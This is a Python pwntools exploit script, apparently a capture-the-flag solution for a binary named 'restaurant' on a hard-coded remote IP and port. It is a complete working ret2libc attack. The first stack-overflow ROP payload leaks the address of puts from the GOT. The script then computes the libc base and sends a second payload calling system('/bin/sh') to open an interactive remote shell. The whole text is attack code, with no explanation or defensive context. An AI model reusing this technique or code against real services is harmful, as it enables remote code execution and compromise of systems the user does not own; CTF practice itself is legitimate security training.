
from pwn import *

context.binary = elf = ELF("./restaurant")
libc = ELF("./libc.so.6")

HOST = "154.57.164.70"
PORT = 32025

p = remote(HOST, PORT)

offset = 40
poprdi = 0x4010a3
ret = 0x40063e

payload = b"A"*offset + p64(poprdi) + p64(elf.got["puts"]) + p64(elf.plt["puts"]) + p64(elf.sym["main"])

p.recvuntil(b"> ")
p.sendline(b"1")

p.recvuntil(b"> ")
p.sendline(payload)

p.recvuntil(b"Enjoy your ")
p.recvuntil(b"A"*offset + p64(poprdi)[:3])

leak = p.recvn(6)
leaked_puts = u64(leak.ljust(8, b"\x00"))

log.info(f"Raw leak: {leak.hex()}")
log.info(f"Leaked puts@GLIBC: {hex(leaked_puts)}")

libc.address = leaked_puts - libc.sym["puts"]

system = libc.sym["system"]
bin_sh = next(libc.search(b"/bin/sh\x00"))

log.info(f"Libc base: {hex(libc.address)}")
log.info(f"system: {hex(system)}")
log.info(f"/bin/sh: {hex(bin_sh)}")

payload2 = b"A"*offset + p64(ret) + p64(poprdi) + p64(bin_sh) + p64(system)

p.recvuntil(b"> ")
p.sendline(b"1")

p.recvuntil(b"> ")
p.sendline(payload2)

p.interactive()
